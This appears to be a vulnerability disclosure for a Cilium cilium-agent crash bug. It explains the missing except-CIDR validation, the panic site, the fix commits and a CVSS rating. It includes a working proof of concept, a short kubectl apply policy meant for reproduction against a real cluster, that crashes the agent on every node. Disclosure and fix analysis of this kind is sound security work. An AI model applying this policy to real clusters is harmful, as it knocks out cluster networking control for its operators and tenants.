# CiliumRabbit — cluster-wide cilium-agent DoS via malformed policy CIDR

| Field | Value |
| --- | --- |
| Product + version | [Cilium](https://github.com/cilium/cilium) cilium-agent `v1.20.5` (and earlier) — eBPF-based Kubernetes CNI |
| CVSS 3.1 | **6.5 MEDIUM** `AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` |
| CWE | CWE-20 (Improper Input Validation) → CWE-617 (reachable panic) → DoS |
| Fix commit | [`86118f1c2e78`](https://github.com/cilium/cilium/commit/86118f1c2e788b2bb0d47925bf2f22d2bb619b05) (merged 2026-11-30, **unreleased** — not in `v1.20.5`) |

**Prominence gate:** `prominence.py --wildcard cilium/cilium` returned UNKNOWN at
build time (GitHub API rate-limit). Manual triage against the same criteria:
**~26.0k stars / ~4.3k forks** (≫ 1000★ floor), **Go** (allowlisted), CNCF-graduated
project, no curriculum/demo/"not an official product" markers ⇒ **PASS**.

## Summary

A `CiliumNetworkPolicy` (CNP) or `CiliumClusterwideNetworkPolicy` (CCNP) whose
`toCIDRSet` rule references a `CiliumCIDRGroup` (`cidrGroupRef` / `cidrGroupSelector`)
and carries a malformed `except` CIDR (e.g. `10.0.0.0/08` — a leading zero in the
prefix length) passes validation **but panics cilium-agent** when the policy is
converted to its internal representation.

Because cilium-agent runs as a DaemonSet (one per node) and every agent watches
and processes **all** policies, a single malicious policy crashes the agent on
**every node** in the cluster. The agent restarts, re-reads the still-persisted
policy, and panics again — a persistent cluster-wide `CrashLoopBackOff` of the
CNI control plane. New pod networking, IPAM and policy enforcement stall until an
administrator notices and deletes the (ostensibly `VALID=True`) policy.

## Vulnerability details

### The validation gap — `pkg/policy/api/rule_validation.go` (v1.20.5)

`CIDRRule.Validate()` returns early for `cidrGroupRef` / `cidrGroupSelector`
rules **without** validating the `except` CIDR list:

```go
if len(c.CIDRGroupRef) > 0 || c.CIDRGroupSelector.LabelSelector != nil {
    return nil // these are selectors;      <-- ExceptCIDRs never validated
}
// ... only the c.Cidr branch walks c.ExceptCIDRs with netip.ParsePrefix
```

### The panic site — `pkg/policy/types/selector.go` (v1.20.5)

`newCIDRSelectorFromRequirements()` trusts that input was validated and panics on
a bad `except` CIDR:

```go
func newCIDRSelectorFromRequirements(key string, reqs Requirements, except []api.CIDR) *CIDRSelector {
	for _, exCIDR := range except {
		lbl, err := labels.IPStringToLabel(string(exCIDR))   // -> netip.ParsePrefix
		if err != nil {
			// Input is validated so this should never happen
			panic(fmt.Sprintf("%q is not a CIDR: %v", exCIDR, err))   // <-- crash
		}
		reqs = append(reqs, NewExceptRequirement(lbl))
	}
	...
}
```

`netip.ParsePrefix("10.0.0.0/08")` rejects the leading-zero prefix length, while
Kubernetes' lenient `net.ParseCIDR` (used by the apiserver / `ipBlock` sloppy
validation on k8s < 1.36) accepts it — so the malformed value survives to the
panic.

### Exploit chain

```
attacker ──kubectl apply CNP/CCNP──▶ k8s apiserver (CRD structural schema only)
                                        │  (semantic CIDR check skipped for cidrGroupRef)
                                        ▼
                            cilium-agent policy watcher (every node)
                                        │  CIDRRule.Validate() -> nil  (VALID=True)
                                        ▼
                            RulesToPolicyEntries() -> newCIDRRuleSelector()
                                        │  passes rule.ExceptCIDRs
                                        ▼
                            newCIDRSelectorFromRequirements()
                                        │  IPStringToLabel("10.0.0.0/08")
                                        │  netip.ParsePrefix -> error
                                        ▼
                            panic("... not a CIDR ... bad bits after slash")
                                        ▼
                            cilium-agent CrashLoopBackOff (all nodes)
```

## Fix

[`86118f1c2e78`](https://github.com/cilium/cilium/commit/86118f1c2e788b2bb0d47925bf2f22d2bb619b05)
adds `except` validation to the `cidrGroupRef` / `cidrGroupSelector` branch:

```diff
 	if len(c.CIDRGroupRef) > 0 || c.CIDRGroupSelector.LabelSelector != nil {
+		for _, p := range c.ExceptCIDRs {
+			if err := p.Validate(); err != nil {
+				return fmt.Errorf("invalid except CIDR %q: %w", p, err)
+			}
+		}
 		return nil // these are selectors;
 	}
```

A companion commit, [`05043b7e180a`](https://github.com/cilium/cilium/commit/05043b7e180ad20a82f644cbe62c040ebeac3717),
fixes the same class on the standard Kubernetes `NetworkPolicy` `ipBlock.cidr`
path (sloppy `net.ParseCIDR` validation on k8s < 1.36 lets `10.0.0.0/08` through
to the same panic).

## Exploitability assessment

| Criterion | Assessment |
| --- | --- |
| Attack vector | Network (Kubernetes API server → cilium-agent) |
| Complexity | Trivial — a single `kubectl apply` of a ~10-line YAML policy |
| Prerequisites | RBAC to create a CNP/CCNP (namespace-scoped) or a standard NetworkPolicy (k8s < 1.36). Commonly granted to app teams in multi-tenant clusters. |
| Impact | DoS of the CNI control plane, cluster-wide (every node's cilium-agent CrashLoops; new pod networking / IPAM / policy updates stall). Existing in-kernel eBPF datapath keeps forwarding, so it is not a *total* traffic outage. |
| Auth | Authenticated (needs K8s API access + policy-create permission). Not pre-auth. |

Honest severity note: this is a **crash DoS**, not memory corruption or RCE.
Severity is `medium` under `PR:L`; in hardened clusters where only cluster-admins
may create policies the practical rating is `PR:H` → **4.9 Medium**.

## Proof-of-concept

`exploit.go` is a faithful port of the three vulnerable functions (error strings
and control flow byte-identical to upstream v1.20.5); it needs only the Go
standard library. It demonstrates, end-to-end:

1. **Vulnerable admission** — the malicious rule passes `Validate()` (nil).
2. **The crash** — `newCIDRSelectorFromRequirements()` panics with the exact
   upstream message `... netip.ParsePrefix("10.0.0.0/08"): bad bits after slash: "08"`.
3. **The fix** — `ValidateFixed()` (commit 86118f1) rejects the same rule.

```
$ bash run.sh
...
[1] Admission (vulnerable ValidateVulnerable):
    -> ACCEPTED (nil)  ===  kubectl get cnp: VALID=True ===
[2] Policy-entry conversion (newCIDRSelectorFromRequirements):
    -> PANIC (cilium-agent crash loop): "10.0.0.0/08" is not a CIDR: ...
       netip.ParsePrefix("10.0.0.0/08"): bad bits after slash: "08"
[3] Admission (fixed ValidateFixed, commit 86118f1):
    -> REJECTED: invalid except CIDR "10.0.0.0/08": ...
```

### Against a real cluster (for a red-team reproduction)

```bash
cat <<'EOF' | kubectl apply -f -
apiVersion: cilium.io/v2
kind: CiliumNetworkPolicy
metadata:
  name: cnp-crash
spec:
  endpointSelector: {}
  egress:
  - toCIDRSet:
    - cidrGroupRef: any-group
      except:
      - 10.0.0.0/08
EOF
kubectl get cnp cnp-crash            # VALID: True
kubectl get pods -n kube-system -l k8s-app=cilium   # CrashLoopBackOff on all nodes
```

## Self-critique — three ways this might *not* fire

1. **k8s ≥ 1.36 strict CIDR validation (companion path only).** The standard
   `NetworkPolicy` `ipBlock` path (05043b7) is mitigated by the apiserver's
   `StrictIPCIDRValidation` (beta/default in 1.36). The CNP/CCNP `cidrGroupRef`
   path (86118f1) is **not** mitigated by any apiserver version — Cilium does its
   own validation, which is where the gap is. Verified by reading the fix diff.
2. **RBAC prevents policy creation.** If no principal (including the attacker) can
   create CNP/CCNP/NetworkPolicy, the path is unreachable. This is the main
   precondition; in clusters that grant namespace policy-create to tenants it is
   realistically reachable. Checked against the watcher flow: `watchResources` →
   `upsertCiliumNetworkPolicyV2` → `RulesToPolicyEntries`.
3. **Agent recovery limits the blast radius.** The in-kernel eBPF datapath keeps
   forwarding existing flows after the agent crashes, so the impact is control-plane
   DoS (new pods / policy / IPAM stall), not a total traffic outage. This is why the
   CVSS is `medium`, not `high`. A single `CiliumClusterwideNetworkPolicy` still
   crashes the agent on *all* nodes simultaneously.

## References

- Fix commit (CNP/CCNP): <https://github.com/cilium/cilium/commit/86118f1c2e788b2bb0d47925bf2f22d2bb619b05>
- Companion fix (k8s NetworkPolicy ipBlock): <https://github.com/cilium/cilium/commit/05043b7e180ad20a82f644cbe62c040ebeac3717>
- Vulnerable file (v1.20.5): `pkg/policy/api/rule_validation.go`, `pkg/policy/types/selector.go`, `pkg/labels/cidr.go`
- Cilium stable releases: <https://github.com/cilium/cilium#stable-releases> (latest: v1.20.5, 2026-11-17)
